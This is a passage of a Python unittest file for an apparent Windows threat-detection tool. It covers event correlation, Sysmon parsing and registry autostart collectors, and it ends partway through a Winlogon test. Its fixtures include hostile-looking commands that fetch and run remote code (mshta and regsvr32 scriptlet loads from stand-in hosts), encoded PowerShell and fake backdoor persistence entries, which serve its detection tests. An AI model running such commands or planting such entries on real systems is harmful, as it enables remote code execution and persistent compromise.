# -*- coding: utf-8 -*-
"""Correlation and the collectors.

The Windows-only collectors (Sysmon, event logs, registry, services, WMI, process listing) are
tested through their pure parsers and with the command runner / `winreg` replaced by fakes, so
the logic is checked here even though no Windows machine is involved. What the fakes encode
(output formats, key layout) comes from the code's own documentation of those formats; it still
needs one run on a real Windows host (see WINDOWS_TEST.md).
"""
import datetime
import json
import os
import re
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from aptguard import correlation  # noqa: E402
from aptguard.collectors import ai_sessions, registry, sysmon, system  # noqa: E402


def F(i, tactic, ip="198.51.100.7", t=1000, domains=(), primary=None, procs=()):
    return {"id": i, "title": i, "severity": "high", "attack": {"id": "T", "tactic": tactic},
            "intel": {"ips": [ip] if ip else [], "domains": list(domains), "primary": primary,
                      "procs": list(procs)},
            "time": t, "source": "x"}


# ================================================================== correlation
class TestCorrelationStages(unittest.TestCase):
    def test_every_tactic_the_rules_use_counts_as_a_stage(self):
        for tactic in ("初始访问", "资源开发", "影响"):
            self.assertIn(tactic, correlation.STAGE_ORDER)
            self.assertEqual(len(correlation.correlate([F("a", tactic), F("b", "执行")])), 1, tactic)

    def test_an_ai_tool_compromise_followed_by_exfiltration_is_one_chain(self):
        chains = correlation.correlate([F("poisoned skill", "初始访问"), F("upload", "外传")])
        self.assertEqual(len(chains), 1)
        self.assertEqual(chains[0]["stages"], ["初始访问", "外传"])

    def test_a_tactic_nobody_knows_still_does_not_make_a_chain(self):
        self.assertEqual(correlation.correlate([F("a", "其他"), F("b", "其他")]), [])

    def test_the_primary_entity_matches_whatever_the_case(self):
        a, b = F("a", "执行", ip=None, primary="Updater"), F("b", "外传", ip=None, primary="updater")
        self.assertEqual(len(correlation.correlate([a, b])), 1)


class TestCorrelationGenericAddresses(unittest.TestCase):
    def chains(self, ip, **kw):
        return correlation.correlate([F("a", "执行", ip), F("b", "外传", ip)], **kw)

    def test_public_resolvers_do_not_link_unrelated_findings(self):
        for ip in ("8.8.8.8", "1.1.1.1", "9.9.9.9", "114.114.114.114"):
            self.assertEqual(self.chains(ip), [], ip)

    def test_local_addresses_do_not_link_either(self):
        for ip in ("127.0.0.1", "10.1.2.3", "192.168.0.8", "172.16.5.5", "169.254.1.1", "0.0.0.0",
                   "224.0.0.251", "100.64.0.9", "::1", "fe80::1", "fd00::5"):
            self.assertEqual(self.chains(ip), [], ip)

    def test_a_real_looking_or_documentation_address_still_links(self):
        for ip in ("203.0.113.90", "198.51.100.7", "45.77.10.20", "2001:db8::5"):
            self.assertEqual(len(self.chains(ip)), 1, ip)

    def test_more_addresses_and_domains_can_be_listed_in_the_config(self):
        self.assertEqual(self.chains("45.77.10.20", generic_ips=["45.77.10.20"]), [])
        d = [F("a", "执行", None, domains=["cdn.example"]), F("b", "外传", None, domains=["cdn.example"])]
        self.assertEqual(len(correlation.correlate(d)), 1)
        self.assertEqual(correlation.correlate(d, generic_domains=["CDN.example"]), [])

    def test_the_analyzer_passes_the_config_through(self):
        from aptguard.analyzer import Analyzer
        from aptguard.config import load_config
        from aptguard.demo import build_demo
        from aptguard.geoip import GeoIP
        from aptguard.intel import IntelStore
        cfg = load_config(None)
        cfg["analysis"]["correlation_generic_ips"] = ["45.77.10.20"]
        cfg["analysis"]["correlation_generic_domains"] = ["cdn.example"]
        cfg["analysis"]["correlation_max_span"] = 1234
        an = Analyzer(cfg, IntelStore(cfg, path="/nonexistent", demo=True), GeoIP())
        ft, dns, local, forensics = build_demo(cfg)
        seen = {}
        orig = correlation.correlate
        correlation.correlate = lambda f, **kw: (seen.update(kw) or [])
        try:
            an.analyze(ft.export({local}), dns, forensics)
        finally:
            correlation.correlate = orig
        self.assertEqual(seen.get("generic_ips"), ["45.77.10.20"])
        self.assertEqual(seen.get("generic_domains"), ["cdn.example"])
        self.assertEqual(seen.get("max_span"), 1234)


class TestCorrelationTimeSpan(unittest.TestCase):
    def trickle(self):
        # a finding every 5 minutes for 3 hours, all sharing one address, alternating stages
        return [F("f%02d" % i, "执行" if i % 2 else "外传", t=i * 300) for i in range(37)]

    def test_a_trickle_is_cut_into_pieces_by_the_span_limit(self):
        chains = correlation.correlate(self.trickle(), max_span=3600)
        self.assertGreater(len(chains), 1)
        for c in chains:
            self.assertLessEqual(c["end"] - c["start"], 3600)

    def test_the_default_allows_a_day(self):
        self.assertEqual(len(correlation.correlate(self.trickle())), 1)

    def test_zero_turns_the_limit_off(self):
        self.assertEqual(len(correlation.correlate(self.trickle(), max_span=0)), 1)

    def test_a_real_gap_still_splits(self):
        fs = [F("a", "执行", t=1000), F("b", "外传", t=1100), F("c", "执行", t=6000), F("d", "外传", t=6100)]
        self.assertEqual(len(correlation.correlate(fs)), 2)


# ================================================================== Sysmon
def ev(eid, image="a.exe", extra=""):
    return ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
            '<EventID>%d</EventID><TimeCreated SystemTime="2026-11-29T10:00:00.000000000Z"/></System>'
            '<EventData><Data Name="SourceImage">%s</Data>%s</EventData></Event>' % (eid, image, extra))


class TestSysmonParsing(unittest.TestCase):
    def test_a_character_xml_forbids_does_not_hide_the_other_events(self):
        events, bad = sysmon.parse_sysmon_xml_ex(ev(8, "good.exe") + "\n" + ev(8, "bad\x01\x1b.exe"))
        self.assertEqual((len(events), bad), (2, 0))
        self.assertEqual(events[0]["SourceImage"], "good.exe")

    def test_an_event_that_cannot_be_parsed_is_counted_and_the_rest_survive(self):
        broken = "<Event><System><EventID>8</EventID></Syste></Event>"
        events, bad = sysmon.parse_sysmon_xml_ex(ev(8, "a.exe") + broken + ev(10, "b.exe"))
        self.assertEqual((len(events), bad), (2, 1))

    def test_only_the_wanted_event_ids_are_kept(self):
        events, _ = sysmon.parse_sysmon_xml_ex(ev(8) + ev(1) + ev(10), wanted=(10,))
        self.assertEqual([e["event_id"] for e in events], [10])
        events, _ = sysmon.parse_sysmon_xml_ex(ev(8) + ev(1), wanted=None)
        self.assertEqual(len(events), 2)

    def test_a_dtd_is_refused(self):
        events, bad = sysmon.parse_sysmon_xml_ex('<!DOCTYPE x [<!ENTITY a "b">]>' + ev(8))
        self.assertEqual((events, bad), ([], 1))

    def test_the_old_function_still_returns_a_list(self):
        self.assertEqual(len(sysmon.parse_sysmon_xml(ev(8))), 1)

    def test_empty_output_is_not_an_error(self):
        self.assertEqual(sysmon.parse_sysmon_xml_ex(""), ([], 0))


class FakeRun(object):
    """subprocess.run replacement answering wevtutil queries by event id."""

    def __init__(self, by_id, rc=0, stderr=b""):
        self.by_id, self.rc, self.stderr, self.calls = by_id, rc, stderr, []

    def __call__(self, args, **kw):
        self.calls.append(args)
        q = next(a for a in args if a.startswith("/q:"))
        eid = int(q.split("EventID=")[1].split(")")[0])
        count = int(next(a for a in args if a.startswith("/c:"))[3:])
        events = self.by_id.get(eid, [])[:count]
        return subprocess.CompletedProcess(args, self.rc, stdout="".join(events).encode("utf-8"),
                                           stderr=self.stderr)


class TestSysmonCollect(unittest.TestCase):
    def setUp(self):
        self.old = (sysmon.IS_WIN, sysmon.subprocess.run)
        sysmon.IS_WIN = True
        self.addCleanup(lambda: (setattr(sysmon, "IS_WIN", self.old[0]),
                                 setattr(sysmon.subprocess, "run", self.old[1])))

    def run_collect(self, fake, limit=5):
        sysmon.subprocess.run = fake
        return sysmon.collect({"analysis": {"sysmon_max_events": limit}})

    def test_each_event_type_is_queried_on_its_own(self):
        fake = FakeRun({8: [ev(8)], 10: [ev(10)], 25: [ev(25)]})
        out = self.run_collect(fake)
        self.assertEqual(len(fake.calls), 3)
        self.assertEqual(sorted(e["event_id"] for e in out["events"]), [8, 10, 25])
        self.assertTrue(out["available"])
        self.assertNotIn("error", out)

    def test_a_flood_of_process_access_events_cannot_push_out_a_remote_thread(self):
        fake = FakeRun({10: [ev(10, "noise%d.exe" % i) for i in range(50)], 8: [ev(8, "inject.exe")]})
        out = self.run_collect(fake, limit=5)
        ids = [e["event_id"] for e in out["events"]]
        self.assertEqual(ids.count(10), 5)
        self.assertEqual(ids.count(8), 1)                         # still there
        self.assertTrue(out["truncated"]["10"])
        self.assertFalse(out["truncated"]["8"])
        self.assertIn("10", out["note"])                          # told that 10 hit its limit

    def test_unreadable_events_are_reported(self):
        out = self.run_collect(FakeRun({8: [ev(8), "<Event><System></Event>"]}))
        self.assertEqual(out["parse_errors"], 1)
        self.assertIn("could not be parsed", out["error"])

    def test_a_failed_query_is_unavailable_with_the_reason(self):
        out = self.run_collect(FakeRun({}, rc=5, stderr="访问被拒绝".encode("gbk")))
        self.assertFalse(out["available"])
        self.assertIn("unreadable", out["error"])

    def test_output_in_the_local_code_page_is_decoded(self):
        old = sysmon.locale.getpreferredencoding
        sysmon.locale.getpreferredencoding = lambda do_setlocale=True: "gbk"
        self.addCleanup(setattr, sysmon.locale, "getpreferredencoding", old)
        self.assertEqual(sysmon._decode("路径".encode("gbk")), "路径")
        self.assertEqual(sysmon._decode("路径".encode("utf-8")), "路径")
        self.assertIsInstance(sysmon._decode(b"\xff\xfe\x80"), str)         # never raises


# ================================================================== processes, tasks, events, hosts
WMIC = ("Node,CommandLine,Name,ParentProcessId,ProcessId,ExecutablePath\r\n"
        'PC,"C:\\Windows\\explorer.exe",explorer.exe,1,10,C:\\Windows\\explorer.exe\r\n'
        'PC,"cmd.exe /c ""echo hi, there""",cmd.exe,10,20,\r\n')
PS_CSV = ('"ProcessId","ParentProcessId","Name","ExecutablePath","CommandLine"\r\n'
          '"10","1","explorer.exe","C:\\Windows\\explorer.exe","C:\\Windows\\explorer.exe"\r\n'
          '"20","10","cmd.exe",,"cmd.exe /c ""echo hi, there"""\r\n')


class TestProcessCollection(unittest.TestCase):
    def setUp(self):
        self.old = (system._run_rc, system._run_ps)
        self.addCleanup(lambda: (setattr(system, "_run_rc", self.old[0]), setattr(system, "_run_ps", self.old[1])))

    def test_both_output_layouts_parse_to_the_same_rows(self):
        for text in (WMIC, PS_CSV):
            rows = system.parse_process_csv(text)
            self.assertEqual([(r["pid"], r["ppid"], r["name"]) for r in rows],
                             [(10, 1, "explorer.exe"), (20, 10, "cmd.exe")])
            self.assertEqual(rows[1]["cmdline"], 'cmd.exe /c "echo hi, there"')

    def test_wmic_is_used_when_it_works(self):
        system._run_rc = lambda args, timeout=20: (0, WMIC, "")
        system._run_ps = lambda *a, **k: self.fail("PowerShell should not run")
        rows = system._processes()
        self.assertEqual([r["parent"] for r in rows], [None, "explorer.exe"])

    def test_a_windows_without_wmic_falls_back_to_powershell(self):
        def no_wmic(args, timeout=20):
            raise FileNotFoundError("wmic")
        system._run_rc = no_wmic
        calls = []
        system._run_ps = lambda script, timeout=40: (calls.append(script) or (0, PS_CSV, ""))
        rows = system._processes()
        self.assertEqual(len(rows), 2)
        self.assertIn("Win32_Process", calls[0])
        self.assertIn("ConvertTo-Csv", calls[0])             # works on PowerShell 2 (Windows 7) too

    def test_wmic_that_prints_nothing_also_falls_back(self):
        system._run_rc = lambda args, timeout=20: (0, "", "")
        system._run_ps = lambda script, timeout=40: (0, PS_CSV, "")
        self.assertEqual(len(system._processes()), 2)

    def test_when_nothing_works_the_error_names_both_attempts(self):
        system._run_rc = lambda args, timeout=20: (1, "", "wmic is not recognized")
        system._run_ps = lambda script, timeout=40: (1, "", "access denied")
        with self.assertRaises(RuntimeError) as cm:
            system._processes()
        self.assertIn("wmic", str(cm.exception))
        self.assertIn("PowerShell", str(cm.exception))


class TestDecoding(unittest.TestCase):
    def test_bytes_that_are_not_valid_in_the_code_page_do_not_raise(self):
        self.assertIsInstance(system._decode(b"abc\xff\xfe\x80"), str)
        self.assertEqual(system._decode("ok".encode("utf-8-sig")), "ok")
        self.assertEqual(system._decode(None), "")


TASKS = ('"PC","\\Microsoft\\Windows\\Good","N/A","Ready","Interactive","N/A","0","MS",'
         '"C:\\Windows\\system32\\good.exe","N/A"\r\n'
         '"PC","\\Evil","N/A","Ready","Interactive","N/A","0","me",'
         '"powershell -enc ZQBjAGgAbwA=","N/A"\r\n'
         '"","","N/A","","","","","","C:\\second\\trigger.exe",""\r\n'
         '"PC","\\Evil","N/A","Ready","Interactive","N/A","0","me","powershell -enc ZQBjAGgAbwA=","N/A"\r\n')
TASKS_ZH = TASKS.replace("Interactive", "仅在用户登录时运行").replace("Ready", "就绪")


class TestScheduledTasks(unittest.TestCase):
    def test_columns_are_read_by_position_whatever_the_language(self):
        for text in (TASKS, TASKS_ZH):
            rows = system.parse_schtasks_csv(text)
            self.assertEqual([r["name"] for r in rows], ["\\Microsoft\\Windows\\Good", "\\Evil"])
            self.assertEqual([r["suspicious"] for r in rows], [False, True])

    def test_a_header_row_in_any_language_does_not_become_a_task(self):
        self.assertEqual(system.parse_schtasks_csv('"主机名","TaskName","下次运行时间"\r\n'), [])
        english = '"HostName","TaskName","Next Run Time","Status","Logon Mode","Last Run Time","Last Result","Author","Task To Run"\r\n'
        self.assertEqual(system.parse_schtasks_csv(english), [])

    def test_the_command_asks_for_no_header(self):
        old = system._run_rc
        seen = []
        system._run_rc = lambda args, timeout=20: (seen.append(args) or (0, TASKS, ""))
        try:
            system._scheduled_tasks()
        finally:
            system._run_rc = old
        self.assertIn("/nh", seen[0])

    def test_a_failure_with_no_output_is_an_error(self):
        old = system._run_rc
        system._run_rc = lambda args, timeout=20: (1, "", "ERROR: access denied")
        try:
            with self.assertRaises(RuntimeError):
                system._scheduled_tasks()
        finally:
            system._run_rc = old


def local_stamp(hour, day=29):
    """A SystemTime (UTC) string for a moment whose LOCAL hour is `hour`."""
    local = datetime.datetime(2026, 11, day, hour, 30).astimezone()
    return local.astimezone(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000000000Z")


def sec_event(eid, hour=12, logon_type=None):
    extra = '<Data Name="LogonType">%s</Data>' % logon_type if logon_type else ""
    return ('<Event xmlns="x"><System><EventID>%d</EventID><TimeCreated SystemTime="%s"/></System>'
            '<EventData>%s</EventData></Event>' % (eid, local_stamp(hour), extra))


class TestEventSummary(unittest.TestCase):
    def setUp(self):
        self.old = system._run_rc
        self.addCleanup(setattr, system, "_run_rc", self.old)

    def fake(self, by_log, rc=None):
        calls = []

        def run(args, timeout=20):
            calls.append(args)
            log = args[2]
            q = next(a for a in args if a.startswith("/q:"))
            ids = [int(i) for i in re.findall(r"EventID=(\d+)", q)]
            out = "".join(e for i in ids for e in by_log.get((log, i), []))
            return (rc if rc is not None else 0), out, ("" if rc in (None, 0) else "Access is denied")
        system._run_rc = run
        return calls

    def test_counts_come_from_event_ids_not_from_translated_text(self):
        self.fake({("Security", 4625): [sec_event(4625)] * 12,
                   ("Security", 4624): [sec_event(4624, 12, 10), sec_event(4624, 3, 2), sec_event(4624, 23, 10)],
                   ("Security", 1102): [sec_event(1102)], ("Security", 4720): [sec_event(4720)] * 2,
                   ("Security", 4728): [sec_event(4728)], ("Security", 4732): [sec_event(4732)]})
        s = system._events()
        self.assertEqual((s["failed_logons"], s["successful_logons"]), (12, 3))
        self.assertEqual((s["rdp_logons"], s["off_hours_logons"]), (2, 2))     # 03:30 and 23:30 local
        self.assertEqual((s["audit_cleared"], s["new_accounts"], s["admin_group_adds"], s["group_changes"]),
                         (1, 2, 2, 2))
        self.assertNotIn("error", s)

    def test_service_installs_are_read_from_the_system_log(self):
        calls = self.fake({("System", 7045): [sec_event(7045)] * 3})
        s = system._events()
        self.assertEqual(s["service_installed"], 3)
        self.assertTrue(any(a[2] == "System" for a in calls))

    def test_each_group_of_events_has_its_own_query(self):
        calls = self.fake({})
        system._events(limit=77)
        self.assertEqual(len(calls), 3)
        self.assertTrue(all("/c:77" in a for a in calls))
        self.assertTrue(all("/f:xml" in a for a in calls))        # XML: ids and field names, not translated text

    def test_a_log_that_cannot_be_read_is_not_reported_as_quiet(self):
        self.fake({}, rc=5)
        s = system._events()
        self.assertEqual(s["failed_logons"], 0)
        self.assertIn("incomplete", s["error"])
        self.assertIn("Security", s["error"])

    def test_the_empty_summary_has_every_key_the_rules_read(self):
        s = system._empty_summary()
        for k in ("failed_logons", "audit_cleared", "new_accounts", "service_installed", "rdp_logons",
                  "off_hours_logons", "admin_group_adds", "group_changes"):
            self.assertEqual(s[k], 0)


class TestCollectForensicsKeepsTheReasons(unittest.TestCase):
    """What a collector could not do must reach the report (the UI shows system_error_* keys)."""

    def test_errors_from_the_new_collectors_are_carried_up(self):
        names = ["IS_WIN", "_processes", "_startup_folder", "_prefetch", "_scheduled_tasks", "_services",
                 "_hosts", "_events", "_wmi", "_firewall", "_basic_host"]
        saved = {n: getattr(system, n) for n in names}
        saved_sysmon = sysmon.collect
        saved_reg = {n: getattr(registry, n) for n in ("collect_run_keys", "collect_winlogon", "collect_ifeo",
                                                       "collect_lsa", "collect_autologon")}

        def boom():
            raise RuntimeError("WMI subscriptions could not be read: access denied")
        try:
            system.IS_WIN = True
            system._processes = lambda: []
            system._startup_folder = lambda: []
            system._prefetch = lambda: []
            system._scheduled_tasks = lambda: []
            system._services = lambda: []
            system._hosts = lambda: []
            system._events = lambda: {"failed_logons": 0, "error": "event log counts are incomplete"}
            system._wmi = boom
            system._firewall = lambda: {"enabled": True}
            system._basic_host = lambda: {}
            for n in saved_reg:
                setattr(registry, n, lambda: [] if n in ("collect_run_keys", "collect_ifeo") else {})
            sysmon.collect = lambda cfg: {"available": True, "events": [], "error": "2 Sysmon event(s) could not be parsed"}
            f = system.collect_forensics({"analysis": {"memscan_enabled": False}})
        finally:
            for n, v in saved.items():
                setattr(system, n, v)
            for n, v in saved_reg.items():
                setattr(registry, n, v)
            sysmon.collect = saved_sysmon
        self.assertEqual(f["wmi"], [])
        self.assertIn("access denied", f["system_error_wmi"])
        self.assertIn("incomplete", f["system_error_events"])
        self.assertIn("could not be parsed", f["system_error_sysmon"])


class TestHosts(unittest.TestCase):
    def test_every_name_on_a_line_is_checked(self):
        rows = system.parse_hosts("127.0.0.1 localhost\n45.77.10.20 cdn.example update.microsoft.com # note\n")
        self.assertEqual([r["host"] for r in rows], ["localhost", "cdn.example", "update.microsoft.com"])
        self.assertEqual([r["suspicious"] for r in rows], [False, False, True])

    def test_comments_blank_lines_and_single_token_lines_are_ignored(self):
        self.assertEqual(system.parse_hosts("# all comment\n\n  \n127.0.0.1\n::1 localhost\n"),
                         [{"ip": "::1", "host": "localhost", "suspicious": False}])

    def test_a_private_address_for_a_microsoft_name_is_not_flagged(self):
        self.assertFalse(system.parse_hosts("0.0.0.0 telemetry.microsoft.com")[0]["suspicious"])


# ================================================================== registry fakes
class FakeWinreg(object):
    """Just enough of winreg: a dict {(hive, path): {"values": {name: (data, type)}}}."""
    HKEY_LOCAL_MACHINE = "HKLM"
    HKEY_CURRENT_USER = "HKCU"
    HKEY_USERS = "HKU"

    def __init__(self, tree):
        self.tree = dict(tree)

    def _node(self, key):
        for (h, k), v in self.tree.items():
            if h == key[0] and k.lower() == key[1].lower():
                return v
        return None

    def OpenKey(self, root, path):
        if self._node((root, path)) is None:
            raise OSError("not found")
        return (root, path)

    def CloseKey(self, key):
        pass

    def EnumValue(self, key, i):
        vals = list(self._node(key).get("values", {}).items())
        if i >= len(vals):
            raise OSError("done")
        name, (data, vtype) = vals[i]
        return name, data, vtype

    def EnumKey(self, key, i):
        prefix = (key[1].lower() + "\\") if key[1] else ""
        depth = len(key[1].split("\\")) if key[1] else 0
        kids = []
        for (h, k) in self.tree:
            if h == key[0] and k.lower().startswith(prefix):
                name = k.split("\\")[depth]
                if name not in kids:
                    kids.append(name)
        if i >= len(kids):
            raise OSError("done")
        return kids[i]


def run_key(values):
    return {"values": {n: (v, 1) for n, v in values.items()}}


class TestRunKeys(unittest.TestCase):
    def setUp(self):
        self.old = registry.winreg
        self.addCleanup(setattr, registry, "winreg", self.old)

    def test_the_32bit_view_and_policy_keys_are_read_and_labelled(self):
        tree = {
            ("HKCU", registry._RUN): run_key({"user": "u.exe"}),
            ("HKLM", registry._RUN): run_key({"native": "n.exe"}),
            ("HKLM", registry._WOW_RUN): run_key({"thirtytwo": "evil32.exe"}),
            ("HKLM", registry._WOW_RUNONCE): run_key({"once32": "o.exe"}),
            ("HKCU", registry._POLICY_RUN): run_key({"pol": "p.exe"}),
            ("HKLM", registry._POLICY_RUN): run_key({"polm": "pm.exe"}),
        }
        registry.winreg = FakeWinreg(tree)
        rows = {r["name"]: r for r in registry.collect_run_keys()}
        self.assertEqual(sorted(rows), ["native", "once32", "pol", "polm", "thirtytwo", "user"])
        self.assertEqual(rows["thirtytwo"]["location"], "HKLM\\WOW6432Node\\Run")
        self.assertEqual(rows["pol"]["location"], "HKCU\\Policies\\Explorer\\Run")
        self.assertEqual(rows["user"]["location"], "HKCU\\Run")
        # the row carries what the delete action needs to reach exactly that value
        self.assertEqual((rows["thirtytwo"]["hive"], rows["thirtytwo"]["path"]), ("HKLM", registry._WOW_RUN))


def vals(**kw):
    """Registry key with REG_SZ values (a list value becomes REG_MULTI_SZ, an int a DWORD)."""
    out = {}
    for n, v in kw.items():
        out[n] = (v, 7 if isinstance(v, list) else 4 if isinstance(v, int) else 1)
    return {"values": out}


class RegBase(unittest.TestCase):
    def setUp(self):
        self.old = registry.winreg
        self.addCleanup(setattr, registry, "winreg", self.old)

    def use(self, tree):
        registry.winreg = FakeWinreg(tree)


class TestMoreRunKeys(RegBase):
    def test_legacy_and_runonceex_keys_are_read_with_the_path_a_delete_needs(self):
        self.use({
            ("HKLM", registry._RUNSERVICES): vals(old="svc.exe"),
            ("HKCU", registry._RUNSERVICESONCE): vals(once="o.exe"),
            ("HKLM", registry._RUNONCEEX): vals(Flags=1),
            ("HKLM", registry._RUNONCEEX + "\\0001"): vals(**{"100": "cmd /c evil.bat"}),
        })
        rows = {r["name"]: r for r in registry.collect_run_keys()}
        self.assertEqual(rows["old"]["location"], "HKLM\\RunServices")
        self.assertEqual(rows["once"]["location"], "HKCU\\RunServicesOnce")
        self.assertEqual((rows["100"]["hive"], rows["100"]["path"]), ("HKLM", registry._RUNONCEEX + "\\0001"))
        self.assertIn("Flags", rows)

    def test_every_loaded_user_hive_is_read_and_the_current_users_is_not_listed_twice(self):
        sid_me, sid_other = "S-1-5-21-1-2-3-1001", "S-1-5-21-1-2-3-1002"
        self.use({
            ("HKU", ""): {"values": {}},
            ("HKU", sid_me): {"values": {}}, ("HKU", sid_other): {"values": {}},
            ("HKU", sid_me + "_Classes"): {"values": {}}, ("HKU", "Volatile"): {"values": {}},
            ("HKU", ".DEFAULT"): {"values": {}},
            ("HKCU", registry._RUN): vals(OneDrive="onedrive.exe"),
            ("HKU", sid_me + "\\" + registry._RUN): vals(OneDrive="onedrive.exe"),     # the same key, seen as HKU
            ("HKU", sid_other + "\\" + registry._RUN): vals(OneDrive="onedrive.exe", Backdoor="C:\\Users\\Public\\b.exe"),
            ("HKU", ".DEFAULT\\" + registry._RUNONCE): vals(sysone="x.exe"),
        })
        rows = registry.collect_run_keys()
        by = {(r["hive"], r["name"]): r for r in rows}
        self.assertIn(("HKCU", "OneDrive"), by)
        self.assertFalse(any(r["path"].startswith(sid_me) for r in rows))            # HKCU already showed it
        other = by[("HKU", "Backdoor")]
        self.assertEqual(other["location"], "HKU\\%s\\Run" % sid_other)
        self.assertEqual(other["path"], sid_other + "\\" + registry._RUN)         # what `reg delete` needs after "HKU\\"
        self.assertIn(("HKU", "sysone"), by)
        self.assertEqual(sum(1 for r in rows if r["name"] == "OneDrive"), 2)         # mine once, the other user's once
        self.assertFalse(any("_Classes" in r["path"] or "Volatile" in r["path"] for r in rows))

    def test_without_hku_support_nothing_breaks(self):
        class NoHku(FakeWinreg):
            HKEY_USERS = None
        registry.winreg = NoHku({("HKCU", registry._RUN): vals(a="a.exe")})
        self.assertEqual([r["name"] for r in registry.collect_run_keys()], ["a"])


class TestAppInit(RegBase):
    def test_dlls_are_listed_with_the_switches(self):
        self.use({("HKLM", registry._APPINIT): vals(AppInit_DLLs="C:\\x\\a.dll, C:\\x\\b.dll c.dll",
                                                    LoadAppInit_DLLs=1, RequireSignedAppInit_DLLs=0),
                  ("HKLM", registry._WOW_APPINIT): vals(AppInit_DLLs="w.dll", LoadAppInit_DLLs=0)})
        rows = {r["view"]: r for r in registry.collect_appinit()}
        self.assertEqual(rows["native"]["dlls"], ["C:\\x\\a.dll", "C:\\x\\b.dll", "c.dll"])
        self.assertTrue(rows["native"]["enabled"])
        self.assertFalse(rows["native"]["require_signed"])
        self.assertFalse(rows["wow64"]["enabled"])
        self.assertEqual((rows["native"]["hive"], rows["native"]["path"], rows["native"]["name"]),
                         ("HKLM", registry._APPINIT, "AppInit_DLLs"))

    def test_an_empty_value_is_nothing(self):
        self.use({("HKLM", registry._APPINIT): vals(AppInit_DLLs="", LoadAppInit_DLLs=1)})
        self.assertEqual(registry.collect_appinit(), [])
        self.use({})
        self.assertEqual(registry.collect_appinit(), [])


class TestActiveSetup(RegBase):
    def test_only_components_with_a_stubpath_are_listed_and_odd_ones_are_marked(self):
        base = registry._ACTIVE_SETUP
        self.use({
            ("HKLM", base): {"values": {}},
            ("HKLM", base + "\\{AAA}"): vals(StubPath="C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\iesetup.dll,IEHardenLMSettings", **{"": "IE Harden"}),
            ("HKLM", base + "\\{BBB}"): vals(**{"": "no stub here"}),
            ("HKLM", base + "\\{CCC}"): vals(StubPath="powershell.exe -nop -enc AAAAAAAA"),
            ("HKLM", base + "\\{DDD}"): vals(StubPath="C:\\Users\\Public\\u.exe /install"),
            ("HKLM", registry._WOW_ACTIVE_SETUP): {"values": {}},
            ("HKLM", registry._WOW_ACTIVE_SETUP + "\\{EEE}"): vals(StubPath="cmd.exe /c start x.bat"),
        })
        rows = {r["component"]: r for r in registry.collect_active_setup()}
        self.assertEqual(sorted(rows), ["{AAA}", "{CCC}", "{DDD}", "{EEE}"])
        self.assertFalse(rows["{AAA}"]["suspicious"])
        for c in ("{CCC}", "{DDD}", "{EEE}"):
            self.assertTrue(rows[c]["suspicious"], c)
        self.assertEqual(rows["{EEE}"]["view"], "wow64")
        self.assertEqual((rows["{CCC}"]["path"], rows["{CCC}"]["name"]), (base + "\\{CCC}", "StubPath"))


class TestAutostartCommandJudgement(unittest.TestCase):
    def test_stock_loader_entries_are_fine_and_odd_ones_are_not(self):
        j = registry.command_suspicious
        self.assertIsNone(j("C:\\Windows\\System32\\rundll32.exe C:\\Windows\\System32\\iesetup.dll,IEHardenLMSettings"))
        self.assertIsNone(j('"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\1\\Installer\\setup.exe" --configure-user-settings'))
        self.assertIsNone(j("regsvr32.exe /s C:\\Program Files\\Vendor\\x.ocx"))
        self.assertIsNone(j(""))
        self.assertIsNone(j("rundll32.exe shell32.dll,Control_RunDLL"))               # a bare name is System32's
        self.assertIsNotNone(j("rundll32.exe C:\\ProgramData\\x\\evil.dll,Run"))
        self.assertIsNotNone(j('regsvr32 /s /n /u /i:http://x/a.sct "D:\\tools\\scrobj.dll"'))
        self.assertIsNotNone(j("mshta.exe http://203.0.113.9/a.hta"))
        self.assertIsNotNone(j("C:\\Users\\bob\\AppData\\Roaming\\x.exe"))


class TestBootAndAppCert(RegBase):
    def sm(self, **kw):
        self.use({("HKLM", registry._SESSION_MGR): vals(**kw)})

    def test_the_default_is_clean(self):
        self.sm(BootExecute=["autocheck autochk *"])
        out = registry.collect_boot_execute()
        self.assertFalse(out["tampered"])
        self.sm(BootExecute=["AutoCheck AutoChk *"], SetupExecute=[])
        self.assertFalse(registry.collect_boot_execute()["tampered"])
        self.use({})
        self.assertFalse(registry.collect_boot_execute().get("tampered", False))

    def test_an_extra_program_is_reported_with_the_default_next_to_it(self):
        self.sm(BootExecute=["autocheck autochk *", "evil"])
        out = registry.collect_boot_execute()
        self.assertTrue(out["tampered"])
        e = out["entries"][0]
        self.assertEqual((e["name"], e["value"], e["default"]), ("bootexecute", ["autocheck autochk *", "evil"], ["autocheck autochk *"]))

    def test_setupexecute_and_platformexecute_must_be_empty(self):
        self.sm(BootExecute=["autocheck autochk *"], SetupExecute=["x"])
        self.assertTrue(registry.collect_boot_execute()["tampered"])
        self.sm(BootExecute=["autocheck autochk *"], PlatformExecute=["y"])
        self.assertTrue(registry.collect_boot_execute()["tampered"])

    def test_appcert_dlls_is_empty_when_the_key_is_absent_and_lists_values_otherwise(self):
        self.use({})
        self.assertEqual(registry.collect_appcert_dlls(), [])
        path = registry._SESSION_MGR + "\\AppCertDlls"
        self.use({("HKLM", path): vals(Evil="C:\\x\\evil.dll")})
        rows = registry.collect_appcert_dlls()
        self.assertEqual([(r["name"], r["value"], r["hive"], r["path"]) for r in rows],
                         [("Evil", "C:\\x\\evil.dll", "HKLM", path)])


class TestWinlogonValues(RegBase):
    PATH = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"

    def setUp(self):
        super().setUp()
        self.old_root = os.environ.get("SystemRoot")
        os.environ["SystemRoot"] = "C:\\Windows"
        self.addCleanup(lambda: os.environ.__setitem__("SystemRoot", self.old_root) if self.old_root is not None
                        else os.environ.pop("SystemRoot", None))

    def wl(self, **kw):
        self.use({("HKLM", self.PATH): vals(**kw)})
        return registry.collect_winlogon()

    def test_the_stock_values_are_clean_in_every_spelling(self):
        for ui in ("C:\\Windows\\system32\\userinit.exe,", "C:\\Windows\\system32\\userinit.exe",
                   "c:\\windows\\SYSTEM32\\Userinit.exe,", " C:\\Windows\\system32\\userinit.exe, "):
            self.assertFalse(self.wl(Shell="explorer.exe", Userinit=ui)["tampered"], ui)

    def test_a_second_program_in_userinit_is_tampering(self):
        out = self.wl(Shell="explorer.exe", Userinit="C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\x.exe")
